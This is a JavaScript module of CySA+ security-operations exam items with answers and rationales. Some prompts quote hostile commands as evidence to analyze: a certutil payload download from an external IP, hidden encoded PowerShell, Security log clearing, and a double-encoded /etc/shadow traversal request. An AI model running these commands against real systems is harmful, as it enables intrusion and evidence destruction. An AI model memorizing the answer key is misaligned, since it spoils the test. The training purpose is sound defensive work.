#!/usr/bin/env node
'use strict';

// CompTIA CySA+ (CS0-003) Domain 1: Security Operations — 99 Original Scenario Items
// Topics: CYSA1.1 (20), CYSA1.2 (20), CYSA1.3 (20), CYSA1.4 (20), CYSA1.5 (19) = 99 items.

const { computeCvss31Base } = require('./comptia_cysa_plus_blueprint.cjs');

const S1 = 'cysa-skill-telemetry-correlation';
const S2 = 'cysa-skill-detection-hunting';

const CYSA_ITEMS_D1 = [
  // ================= CYSA1.1 (20 items) =================
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A SOC analyst correlates a workstation Sysmon alert timestamped `2026-10-14T13:15:20-04:00` with a cloud proxy log recorded in UTC at `2026-10-14T17:17:05Z`. What is the true chronological order and elapsed interval between these two events?',
    answer: 'Sysmon fired first, 105 seconds prior to the cloud proxy event.',
    distractors: [
      'The cloud proxy event fired first, 4 hours and 2 minutes before Sysmon.',
      'Sysmon fired second, 225 seconds after the outbound cloud proxy request.',
      'Both events occurred at the exact same second once DST offsets are removed.',
    ],
    rationale: 'Converting `13:15:20-04:00` to UTC adds 4 hours, yielding `17:15:20Z`; comparing `17:15:20Z` against `17:17:05Z` proves the workstation Sysmon process event preceded the proxy connection by exactly 105 seconds.',
    wrongReasons: [
      'subtracting or ignoring the `-04:00` offset compares local EDT directly against UTC without normalization.',
      'adding the offset in the wrong direction places the endpoint event at `09:15:20Z` or inverts causality.',
      'a 1-minute-45-second gap remains after converting `13:15:20-04:00` into `17:15:20Z`.',
    ],
    verify: () => (Date.parse('2026-10-14T17:17:05Z') - Date.parse('2026-10-14T13:15:20-04:00')) / 1000 === 105,
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An enterprise SIEM ingests an average of `3,000` events per second (EPS) with a mean normalized event size of `500` bytes. Assuming a `3:1` index compression ratio, how much daily disk storage is consumed?',
    answer: '43.2 GB per day of compressed SIEM index storage.',
    distractors: [
      '129.6 GB per day of compressed SIEM index storage.',
      '14.4 GB per day of compressed SIEM index storage.',
      '388.8 GB per day of compressed SIEM index storage.',
    ],
    rationale: 'Raw daily ingestion equals `3,000 EPS * 500 bytes * 86,400 seconds = 129,600,000,000 bytes` (`129.6 GB/day`), and dividing by the `3:1` compression ratio yields `43.2 GB/day` of disk usage.',
    wrongReasons: [
      '129.6 GB represents the uncompressed raw daily byte volume before applying the 3:1 compression ratio.',
      '14.4 GB divides the raw volume by 9 instead of the stated 3:1 storage compression factor.',
      '388.8 GB multiplies the raw daily ingestion by 3 rather than dividing for compression.',
    ],
    verify: () => Math.abs(((3000 * 500 * 86400) / 1e9) / 3 - 43.2) < 1e-9,
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'A Zeek network sensor placed on the outside interface of an edge firewall logs malicious C2 callbacks from `203.0.113.10`, the company\'s PAT egress IP, without identifying which laptop is infected. Which architectural change fixes this blind spot?',
    answer: 'Mirror or TAP internal VLAN traffic prior to outbound NAT translation.',
    distractors: [
      'Enable BGP route-flap damping on the ISP demarcation router.',
      'Switch syslog transport on the external sensor from UDP 514 to TCP 6514.',
      'Shorten DHCP lease durations on internal wireless subnets to ten minutes.',
    ],
    rationale: 'Outbound Port Address Translation (PAT) rewrites every internal RFC 1918 source IP to `203.0.113.10`; placing a passive TAP or SPAN feed on the inside interface before NAT preserves true client IPs.',
    wrongReasons: [
      'BGP route stability controls WAN routing advertisements and never exposes internal pre-NAT workstation addresses.',
      'TLS syslog transport protects log confidentiality in transit without restoring source IPs stripped by PAT.',
      'rapid DHCP churn actually complicates host attribution unless DHCP lease logs are tightly correlated.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'evaluate',
    prompt: 'During a 10 Gbps DDoS burst, a SOC notices its switch SPAN port dropped `38%` of mirrored packets, blinding Suricata to an embedded SQLi exploit. Which hardware change prevents packet loss on full-duplex 10 Gbps links?',
    answer: 'Install an inline passive optical network TAP feeding a packet broker.',
    distractors: [
      'Reconfigure the existing switch port from SPAN to RSPAN across trunk VLANs.',
      'Lower the switch interface MTU from 1500 bytes down to 576 bytes.',
      'Enable Spanning Tree PortFast on the Suricata management NIC.',
    ],
    rationale: 'Switch ASICs deprioritize oversubscribed SPAN ports when full-duplex TX+RX traffic (`up to 20 Gbps` combined on a 10G link) exceeds buffer capacity, whereas a passive optical TAP splits light physically with zero packet drops.',
    wrongReasons: [
      'RSPAN encapsulates mirrored traffic across VLAN trunks and suffers even greater oversubscription under DDoS load.',
      'shrinking interface MTU fragments legitimate frames and increases per-packet switching overhead.',
      'Spanning Tree PortFast accelerates link-up state transitions without increasing mirror port throughput.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A Tokyo branch firewall (`UTC+09:00`) records an inbound exploit at `2026-11-05T02:10:00+09:00`, while the London SIEM (`UTC+00:00`) shows an internal AD lockout at `2026-11-04T17:14:30Z`. Which event happened earlier and by how many seconds?',
    answer: 'The Tokyo exploit occurred 270 seconds before the London AD lockout.',
    distractors: [
      'The London AD lockout occurred 8 hours and 55 minutes before Tokyo.',
      'The Tokyo exploit occurred 9 hours and 4 minutes after the AD lockout.',
      'The London AD lockout occurred 330 seconds before the Tokyo exploit.',
    ],
    rationale: 'Subtracting 9 hours from `2026-11-05T02:10:00+09:00` crosses midnight backward to `2026-11-04T17:10:00Z`, which is 4 minutes 30 seconds (`270 seconds`) earlier than `17:14:30Z`.',
    wrongReasons: [
      'comparing raw calendar dates (`Nov 4` vs `Nov 5`) without subtracting `+09:00` misorders cross-dateline events.',
      'adding 9 hours instead of subtracting shifts the JST timestamp in the wrong direction.',
      '17:10:00Z precedes 17:14:30Z by 270 seconds rather than trailing it by 330 seconds.',
    ],
    verify: () => (Date.parse('2026-11-04T17:14:30Z') - Date.parse('2026-11-05T02:10:00+09:00')) / 1000 === 270,
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Which Windows Sysmon Event ID provides cryptographic file hashes (`IMPHASH`, `SHA256`) and full parent command-line context every time a new executable launches?',
    answer: 'Sysmon Event ID 1 (Process Creation).',
    distractors: [
      'Windows Security Event ID 4625 (Failed Account Logon).',
      'Sysmon Event ID 22 (DNSEvent Query Completed).',
      'Windows System Event ID 6008 (Unexpected Shutdown).',
    ],
    rationale: 'Sysmon Event ID 1 logs detailed Process Creation telemetry including `Image`, `CommandLine`, `ParentImage`, `ParentCommandLine`, and configured `Hashes` (`SHA256`, `IMPHASH`), outperforming default OS auditing.',
    wrongReasons: [
      'Security Event ID 4625 records failed authentication attempts and status codes rather than binary process launches.',
      'Sysmon Event ID 22 captures client DNS resolution queries and answers rather than executable creation hashes.',
      'System Event ID 6008 reports an unclean OS reboot rather than per-process command-line telemetry.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'To enable equivalent process command-line visibility using native Windows Security auditing without Sysmon, which policy and Group Policy setting must an engineer enable?',
    answer: 'Audit Process Creation (Event ID 4688) with command-line inclusion.',
    distractors: [
      'Audit Removable Storage (Event ID 4663) with SACL inheritance.',
      'Audit Kerberos Authentication Service (Event ID 4768) only.',
      'Enable NetBIOS over TCP/IP WINS lookup logging on adapters.',
    ],
    rationale: 'Enabling `Audit Process Creation` generates Windows Security Event ID 4688, and enabling `Include command line in process creation events` populates the full argument string needed to spot `-enc` or LOLBin abuse.',
    wrongReasons: [
      'Event ID 4663 tracks object/removable-media access attempts rather than process command-line arguments.',
      'Event ID 4768 records Kerberos TGT requests on domain controllers without endpoint process execution details.',
      'legacy WINS/NetBIOS name resolution logs provide zero visibility into local command-line execution.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'A roaming executive laptop was compromised offline on a hotel Wi-Fi at `09:00Z` while disconnected from corporate VPN, and reconnected at `14:30Z` when its agent uploaded queued logs. Which SIEM field must the analyst sort on to reconstruct the attack sequence?',
    answer: 'Original event generation timestamp (`EventTime` / `_time` at creation).',
    distractors: [
      'SIEM collector ingestion receipt timestamp (`_indextime` / `ReceivedAt`).',
      'SOAR ticket creation sequence number assigned after alert triage.',
      'DHCP VPN pool IP lease timestamp recorded at `14:30Z`.',
    ],
    rationale: 'Buffered endpoint logs uploaded hours later carry an ingestion timestamp near `14:30Z`, so sorting by collector receipt time collapses five hours of attack steps into a single burst; original event generation time preserves true execution order (provided host clock skew is checked).',
    wrongReasons: [
      'collector ingestion time reflects when the VPN batch upload arrived rather than when each malicious command executed.',
      'SOAR ticket IDs are assigned downstream after correlation rules run and cannot order raw host events.',
      'the 14:30Z VPN lease timestamp marks reconnection rather than the 09:00Z offline exploitation chain.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'Which telemetry format captures unidirectional 5-tuple conversation metadata (source/destination IP, ports, protocol, packet count, and byte count) without storing application-layer packet payloads?',
    answer: 'NetFlow / IPFIX flow records.',
    distractors: [
      'Full-packet PCAP ring buffers (`tcpdump -s 0`).',
      'Endpoint Volatility raw memory dumps (`.raw`).',
      'Web Application Firewall request-body audit logs.',
    ],
    rationale: 'NetFlow, sFlow, and IPFIX summarize Layer 3/4 session headers, byte/packet volumes, TCP flags, and durations at compact storage cost without recording Layer 7 payloads.',
    wrongReasons: [
      'full-snaplen PCAP captures record complete frame headers and application payloads at high storage cost.',
      'Volatility memory dumps capture host RAM structures rather than router/switch network flow summaries.',
      'WAF audit logs inspect decrypted HTTP headers and POST bodies rather than Layer 3/4 router flow tuples.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A SOC receives firewall logs naming client address `src_ip`, proxy logs naming it `c-ip`, and Linux auditd logs naming it `addr`. Which SIEM processing stage maps all three fields into a single canonical `source.ip` attribute?',
    answer: 'Schema normalization and parsing (e.g., ECS / CIM mapping).',
    distractors: [
      'Cold-tier WORM archival compression after ninety days.',
      'Cryptographic log signing via syslog-ng hash chains.',
      'DNS sinkholing of uncategorized external domains.',
    ],
    rationale: 'SIEM parsing and normalization map vendor-specific field names (`src_ip`, `c-ip`, `addr`) into a shared common information model (such as Elastic Common Schema or Splunk CIM) so one cross-source correlation rule works everywhere.',
    wrongReasons: [
      'archival compression reduces long-term cold storage footprint without harmonizing field names for live correlation.',
      'cryptographic log signing proves log integrity against tampering without translating disparate field schemas.',
      'DNS sinkholing redirects malicious domain lookups rather than normalizing multi-vendor SIEM fields.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'Why should an enterprise configure Stratum 1/2 NTP authentication (symmetric key or NTS) on critical domain controllers and SIEM log forwarders?',
    answer: 'Prevent spoofed NTP responses from skewing log timelines or breaking Kerberos.',
    distractors: [
      'Encrypt outbound Syslog payload strings across unauthenticated UDP port 514.',
      'Compress Windows Event EVTX files by fifty percent prior to forwarding.',
      'Automatically block RFC 1918 lateral SMB sessions between workstations.',
    ],
    rationale: 'Unauthenticated NTP can be spoofed to shift system clocks beyond Kerberos\'s 5-minute replay tolerance (causing auth DoS or replay risks) and corrupt forensic timestamp alignment across the SIEM.',
    wrongReasons: [
      'NTP synchronizes system clocks over UDP 123 and never encrypts syslog messages on UDP 514.',
      'time synchronization protocols do not compress binary Windows EVTX log files.',
      'SMB lateral movement is restricted via host firewalls and VLAN ACLs rather than NTP authentication.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'Security wants deep HTTP URI, TLS certificate, DNS answer, and SMB filename logs across a 5 Gbps campus core for 60 days, but only has `8 TB` of sensor disk (`full PCAP` would consume `270 TB`). Which deployment best meets this goal?',
    answer: 'Deploy Zeek (Bro) transaction metadata logs plus selective smart PCAP on alerts.',
    distractors: [
      'Store full-packet PCAP for the last four hours only and discard all metadata.',
      'Sample 1 out of every 10,000 packets with sFlow and disable DNS logging.',
      'Forward raw binary switch RAM dumps to a public S3 bucket every minute.',
    ],
    rationale: 'Zeek extracts rich protocol-level structured logs (`conn.log`, `dns.log`, `http.log`, `ssl.log`, `smb_files.log`) at ~1–2% of full PCAP storage while pairing cleanly with alert-triggered PCAP capture for 60-day hunting.',
    wrongReasons: [
      'a 4-hour rolling PCAP window fails completely whenever dwell time or threat hunting spans days or weeks.',
      '1-in-10,000 packet sampling misses single-packet DNS tunneling queries, TLS certs, and SMB file names.',
      'switch RAM dumps do not provide indexed 60-day Layer 7 protocol logs and create severe exposure if public.',
    ],
    verify: () => (5e9 / 8) * 86400 * 60 / 1e12 > 250,
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'On a RHEL 9 Linux web server, which log file or subsystem primarily records `sshd` public-key logins, failed password attempts, and `sudo` privilege escalations?',
    answer: '`/var/log/secure` (and `journalctl -u sshd` / `auditd`).',
    distractors: [
      '`/var/log/cups/access_log` print spooler ledger.',
      '`/etc/fstab` static filesystem mount configuration table.',
      '`/var/spool/cron` scheduled user job directory.',
    ],
    rationale: 'RHEL/Rocky/CentOS systems write PAM authentication, `sshd`, and `sudo` privilege events to `/var/log/secure` (Debian/Ubuntu uses `/var/log/auth.log`) alongside `systemd-journald` and `auditd`.',
    wrongReasons: [
      'CUPS logs record network printing jobs rather than SSH or sudo authentication.',
      '`/etc/fstab` is a static boot mount configuration file rather than a runtime security event log.',
      '`/var/spool/cron` stores user cron schedules rather than interactive SSH authentication records.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A Kubernetes cluster streams container `stdout` application logs to the SIEM, yet the SOC missed a container escape where an attacker mounted the host `/etc` directory via a privileged pod spec. Which missing log source catches pod creation and RBAC changes?',
    answer: 'Kubernetes API Server Audit Logs (`kube-apiserver` audit policy).',
    distractors: [
      'Frontend CDN edge cache-hit ratio metrics.',
      'PostgreSQL slow-query performance execution plans.',
      'Desktop printer SNMP community trap notifications.',
    ],
    rationale: 'Kubernetes `kube-apiserver` Audit Logs record every authenticated control-plane API call—including `pods/create` with `privileged: true` or `hostPath` volume mounts, `pods/exec`, and `ClusterRoleBinding` modifications.',
    wrongReasons: [
      'CDN cache metrics measure static asset delivery and have zero visibility into Kubernetes control-plane API calls.',
      'database query explain plans track SQL indexing efficiency rather than privileged pod specifications.',
      'printer SNMP traps are unrelated to container orchestration or hostPath privilege escalation.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'apply',
    prompt: 'An analyst enables PowerShell Script Block Logging on Windows endpoints. Which Event ID in `Microsoft-Windows-PowerShell/Operational` records the deobfuscated script code actually compiled by the engine?',
    answer: 'PowerShell Operational Event ID 4104.',
    distractors: [
      'Windows Security Event ID 1102 (Audit Log Cleared).',
      'Windows System Event ID 7036 (Service State Change).',
      'Active Directory Event ID 4720 (User Account Created).',
    ],
    rationale: 'PowerShell Event ID 4104 (Script Block Logging) captures the full content of executed script blocks—including dynamically unwrapped `Invoke-Expression` layers—making fileless PowerShell payloads visible to the SOC.',
    wrongReasons: [
      'Security Event ID 1102 alerts that an administrator cleared the Security EVTX log rather than capturing script blocks.',
      'System Event ID 7036 logs service start/stop transitions without recording PowerShell script bodies.',
      'Event ID 4720 records new user provisioning rather than PowerShell runtime deobfuscation.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'A SOC sizes a regional syslog forwarder cluster handling `8,000 EPS` during business hours with a `2.5x` peak burst factor. Each worker node is benchmarked to parse `5,000 EPS` safely. Using `N+1` high-availability sizing, how many worker nodes are required?',
    answer: '5 syslog forwarder worker nodes (`4` active capacity + `1` HA spare).',
    distractors: [
      '2 syslog forwarder worker nodes (`1` active + `1` HA spare).',
      '3 syslog forwarder worker nodes (`2` active + `1` HA spare).',
      '9 syslog forwarder worker nodes (`8` active + `1` HA spare).',
    ],
    rationale: 'Peak burst ingestion is `8,000 * 2.5 = 20,000 EPS`; dividing `20,000 EPS` by `5,000 EPS/node` requires `4` nodes to sustain peak load without drops, plus `1` N+1 failover node = `5` total nodes.',
    wrongReasons: [
      '2 nodes provide only 5,000 EPS upon single-node failover, dropping 75% of peak burst traffic.',
      '3 nodes cover 10,000 EPS on failover, which handles baseline 8,000 EPS but drops half of a 20,000 EPS burst.',
      '9 nodes over-provision capacity for 40,000 EPS rather than the calculated 20,000 EPS burst.',
    ],
    verify: () => Math.ceil((8000 * 2.5) / 5000) + 1 === 5,
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'When an adversary runs `wevtutil cl Security` on a compromised Windows server, which single high-priority event is written immediately to the fresh Security log?',
    answer: 'Event ID 1102 (The audit log was cleared).',
    distractors: [
      'Event ID 4624 (An account was successfully logged on).',
      'Event ID 4776 (The computer attempted to validate NTLM credentials).',
      'Event ID 5156 (The Windows Filtering Platform permitted a connection).',
    ],
    rationale: 'Clearing the Windows Security event log via `wevtutil` or Event Viewer immediately generates Security Event ID 1102 (and System Event ID 104 for System logs), which real-time SIEM forwarding captures before the local wipe.',
    wrongReasons: [
      'Event ID 4624 records successful session logons rather than anti-forensic log wiping.',
      'Event ID 4776 tracks NTLM credential validation on a domain controller or local SAM.',
      'Event ID 5156 logs allowed host firewall connections rather than audit-log tampering.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'evaluate',
    prompt: 'Encrypted TLS 1.3 web traffic prevents a corporate NIDS from inspecting HTTP headers while privacy regulations prohibit decrypting employee healthcare and banking portals. Which policy balances visibility and compliance?',
    answer: 'Perform TLS inspection with category-based bypass for healthcare and finance.',
    distractors: [
      'Decrypt 100% of employee traffic including HIPAA and banking portals.',
      'Disable TLS inspection enterprise-wide across all uncategorized domains.',
      'Block TCP port 443 outbound and allow cleartext HTTP port 80 instead.',
    ],
    rationale: 'Selective TLS forward-proxy inspection decrypts general/uncategorized/newly registered domains where malware C2 hides while maintaining strict certificate/category bypass lists for regulated healthcare and financial domains.',
    wrongReasons: [
      'universal decryption captures sensitive PHI and banking credentials inside proxy logs, violating privacy and compliance boundaries.',
      'disabling TLS inspection globally blinds NIDS/DLP to over 90% of modern HTTPS malware delivery and C2 channels.',
      'blocking HTTPS port 443 breaks virtually every modern SaaS and enterprise web application.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A SOC analyst correlates DNS query logs with DHCP lease logs after spotting a sinkholed lookup from `10.40.12.88` at `11:05Z`. Why is DHCP log retention critical in dynamic wireless environments?',
    answer: 'It maps ephemeral RFC 1918 IP leases to MAC addresses and hostnames at `11:05Z`.',
    distractors: [
      'It decrypts TLS 1.3 application payloads exchanged by `10.40.12.88`.',
      'It lists all kernel drivers loaded into Windows memory on `10.40.12.88`.',
      'It blocks ARP spoofing on unmanaged Layer 2 workgroup switches.',
    ],
    rationale: 'Because wireless clients rotate dynamic IPs frequently, `10.40.12.88` at `15:00Z` may belong to a different user than at `11:05Z`; historical DHCP (`DORA` ACK) + 802.1X RADIUS logs bind that exact IP at `11:05Z` to a specific MAC, hostname, and user.',
    wrongReasons: [
      'DHCP assigns network configuration parameters and holds zero cryptographic keys for TLS session decryption.',
      'kernel driver telemetry requires host EDR or Sysmon Event ID 6 rather than network DHCP logs.',
      'Dynamic ARP Inspection (DAI) on managed switches prevents ARP spoofing, whereas DHCP logs provide historical attribution.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.1', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'evaluate',
    prompt: 'An organization forwards syslog over UDP 514 across a WAN tunnel to its central SIEM. During a 12-minute WAN outage, `4.2 million` firewall events are permanently lost. Which architectural upgrade prevents transport loss and eavesdropping?',
    answer: 'Deploy local store-and-forward disk buffering over mutually authenticated TLS (TCP 6514 / RELP).',
    distractors: [
      'Keep stateless UDP 514 transport and increase the WAN router TTL to 255.',
      'Switch from UDP 514 to ICMP Echo tunneling without local disk queues.',
      'Truncate syslog messages to 64 bytes so UDP datagrams travel faster.',
    ],
    rationale: 'Replacing fire-and-forget UDP 514 with a local disk-backed syslog-ng/rsyslog queue over TLS (RFC 5425 TCP 6514 or RELP) guarantees application-layer delivery acknowledgments, disk spooling during WAN outages, and encryption in transit.',
    wrongReasons: [
      'IPv4 hop-count TTL has no effect on packet drops during a WAN circuit outage over stateless UDP.',
      'ICMP tunneling lacks reliable congestion/acknowledgment semantics and still loses unspooled events.',
      'truncating messages destroys critical IOC fields while still losing every UDP packet during link downtime.',
    ],
  },

  // ================= CYSA1.2 (20 items) =================
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'EDR captures the command `powershell.exe -NoP -W Hidden -Enc Z2V0LWxvY2F0aW9u` on a developer laptop, followed immediately by `certutil.exe -urlcache -split -f http://198.51.100.25/up.bin C:\\ProgramData\\up.dll`. What technique is `certutil.exe` performing?',
    answer: 'Living-off-the-Land binary (LOLBin) ingress tool transfer.',
    distractors: [
      'Routine Active Directory Enterprise Root CA CRL publication.',
      'Windows BitLocker TPM PCR hardware attestation sealing.',
      'Kernel crash-dump symbol resolution against Microsoft servers.',
    ],
    rationale: 'Attackers abuse Microsoft-signed `certutil.exe` with `-urlcache -split -f` as a Living-off-the-Land Binary (LOLBin, ATT&CK `T1105`) to download secondary malicious payloads (`up.dll`) past naive application-control rules.',
    wrongReasons: [
      'legitimate CA administrators do not pull `.bin` into `C:\\ProgramData\\up.dll` from raw external IPs after hidden PowerShell.',
      '`manage-bde` and TPM services handle BitLocker attestation rather than `certutil -urlcache` HTTP downloads.',
      'Windows debugger symbol servers pull `.pdb` symbols via `symchk`/`windbg` rather than `certutil` into `ProgramData`.',
    ],
    verify: () => Buffer.from('Z2V0LWxvY2F0aW9u', 'base64').toString('utf8') === 'get-location',
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'Zeek connection logs show workstation `10.12.4.91` initiating HTTPS POSTs of `312 bytes` to `192.0.2.88` with consecutive inter-arrival intervals of `78s, 91s, 69s, 84s, 90s, 72s`. Which C2 configuration best matches this telemetry?',
    answer: 'An 80-second sleep interval configured with approximately 15% jitter.',
    distractors: [
      'A 300-second sleep interval configured with 5% jitter.',
      'Interactive human web browsing across multimedia streaming sites.',
      'Continuous unthrottled SMB bulk file replication at line rate.',
    ],
    rationale: 'An `80-second` base beacon with `15%` jitter produces uniform inter-arrival bounds of `[80 * 0.85, 80 * 1.15] = [68s, 92s]`, matching all observed intervals (`69s–91s`) and fixed `312-byte` heartbeat sizes.',
    wrongReasons: [
      'a 300s +/- 5% beacon fires every 285s to 315s, more than triple the observed 69s-91s cadence.',
      'human web browsing exhibits Pareto/bursty timing and widely varying response sizes rather than fixed 312-byte heartbeats.',
      'bulk SMB replication runs over TCP 445 in sustained megabyte streams rather than sparse 80-second HTTPS POSTs.',
    ],
    verify: () => {
      const lo = 80 * 0.85; const hi = 80 * 1.15;
      return [78, 91, 69, 84, 90, 72].every((x) => x >= lo && x <= hi);
    },
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'Passive DNS telemetry reveals `240` TXT queries per minute from `10.8.3.19` formatted as `<64-hex-chars>.sync.attacker-cdn.net` with zero browser HTTP connections to that domain. How many kilobytes (`1 KB = 1,000 bytes`) of raw data are exfiltrated over 5 minutes?',
    answer: '38.4 KB exfiltrated covertly via DNS tunneling.',
    distractors: [
      '76.8 KB cached legitimately via DNSSEC NSEC3 validation.',
      '7.68 KB transmitted via standard DHCP option-82 renewal.',
      '192.0 KB uploaded via opportunistic DNS-over-HTTPS.',
    ],
    rationale: 'Each 64-character hexadecimal label encodes `64 / 2 = 32 bytes`; at `240 queries/min` for `5 minutes` (`1,200 queries`), total exfiltrated payload equals `1,200 * 32 = 38,400 bytes` (`38.4 KB`) via DNS tunneling.',
    wrongReasons: [
      '76.8 KB forgets that two hexadecimal characters encode one byte (`64 hex chars = 32 bytes`, not 64 bytes).',
      '7.68 KB computes only a single 1-minute slice instead of the full 5-minute exfiltration window.',
      '192.0 KB multiplies by 5 a second time, and standard UDP/53 TXT queries are distinct from DoH.',
    ],
    verify: () => (64 / 2) * 240 * 5 / 1000 === 38.4,
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'foundational', cognitiveProcess: 'apply',
    prompt: 'While inspecting Windows Task Manager and Sysmon logs, an analyst spots `svchost.exe` running from `C:\\Users\\Public\\svchost.exe` with parent process `explorer.exe`. Which two indicators prove this process is malicious?',
    answer: 'Non-System32 file path and `explorer.exe` parent instead of `services.exe`.',
    distractors: [
      'Lowercase filename spelling and absence of TCP port 80 listeners.',
      'Multiple `svchost.exe` instances running simultaneously on one host.',
      'Execution under `NT AUTHORITY\\NETWORK SERVICE` with `-k netsvcs`.',
    ],
    rationale: 'Legitimate Windows `svchost.exe` binaries reside strictly in `C:\\Windows\\System32\\` (or `SysWOW64\\`) and are spawned by `services.exe` with `-k <group>` flags; running from `C:\\Users\\Public` under `explorer.exe` is classic masquerading (`T1036.005`).',
    wrongReasons: [
      'legitimate `svchost.exe` uses lowercase naming and rarely listens on TCP port 80.',
      'Windows 10/11 routinely runs dozens of legitimate isolated `svchost.exe` service host processes.',
      '`NETWORK SERVICE` with `-k netsvcs` is a completely normal service-host execution profile.',
    ],
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'A web server access log shows `GET /download?report=%252e%252e%252f%252e%252e%252fetc%252fshadow HTTP/1.1` returning `200 OK` (`1,840 bytes`). What evasion technique did the attacker use, and did it succeed?',
    answer: 'Double URL-encoded directory traversal that successfully returned `/etc/shadow`.',
    distractors: [
      'Blocked SQL UNION injection rejected by the upstream reverse proxy.',
      'Harmless UTF-8 locale negotiation for localized PDF report names.',
      'Cross-Site Request Forgery blocked before reaching the filesystem.',
    ],
    rationale: 'Encoding `%` (`0x25`) a second time turns `%2e%2e%2f` into `%252e%252e%252f` to slip past single-decode WAF filters; when the backend decoded twice, HTTP `200 OK` with `1,840 bytes` indicates `/etc/shadow` was read and returned!',
    wrongReasons: [
      'an HTTP `200 OK` payload of 1,840 bytes indicates successful delivery rather than a `403` proxy block, and no SQL syntax is present.',
      '`%252e` decodes to `%2e` -> `.`, targeting Linux password hashes in `/etc/shadow` rather than PDF localization.',
      'CSRF exploits state-changing authenticated browser cookies rather than double-encoded server file path traversal.',
    ],
    verify: () => decodeURIComponent(decodeURIComponent('%252e%252e%252fetc%252fshadow')).endsWith('etc/shadow'),
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'moderate', cognitiveProcess: 'analyze',
    prompt: 'An analyst inspects a suspicious Linux binary saved as `/tmp/.font-cache.jpg`. Its first four hexadecimal bytes are `7f 45 4c 46`. What is this file actually?',
    answer: 'A compiled Linux ELF executable disguised with a `.jpg` extension.',
    distractors: [
      'A valid JPEG image header (`FF D8 FF E0`) stored in `/tmp`.',
      'A Windows 64-bit Portable Executable (`4D 5A`) DLL library.',
      'A password-protected ZIP archive (`50 4B 03 04`) of TrueType fonts.',
    ],
    rationale: 'Hex bytes `7F 45 4C 46` (`\\x7fELF` in ASCII) are the magic header of a Linux/Unix Executable and Linkable Format (ELF) binary hidden in `/tmp` behind a dot-prefixed `.jpg` extension.',
    wrongReasons: [
      'valid JPEG images begin with magic bytes `FF D8 FF`, not `7F 45 4C 46`.',
      'Windows PE executables and DLLs begin with `4D 5A` (`MZ`), not `7F 45 4C 46`.',
      'ZIP/JAR/DOCX archives begin with `50 4B 03 04` (`PK`), not `7F 45 4C 46`.',
    ],
    verify: () => Buffer.from('7f454c46', 'hex').slice(1).toString('ascii') === 'ELF',
  },
  {
    chapter: 1, topicId: 'CYSA1.2', practiceId: S1, difficulty: 'challenging', cognitiveProcess: 'analyze',
    prompt: 'Zeek `ssl.log` shows a host sending HTTP `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/128.0`, yet its client TLS `JA3` hash matches `python-requests/urllib3` (`3b5074b1b5d032e5620f69f9f700ff0e`) to an unknown IP. What does this mismatch reveal?',
    answer: 'A scripted tool or implant spoofing a Chrome User-Agent header.',
    distractors: [
      'Normal Google Chrome automatic background extension updates.',
      'TLS 1.3 Perfect Forward Secrecy rotating cipher suites per tab.',
      'Hardware NIC TCP checksum offloading corrupting HTTP headers.',
    ],
    rationale: 'Attackers trivially spoof plaintext HTTP `User-Agent` strings inside TLS tunnels, but `JA3` hashes the TLS `ClientHello` version, cipher suites, and extensions—exposing the underlying Python/Go/Cobalt Strike TLS stack.',
    wrongReasons: [
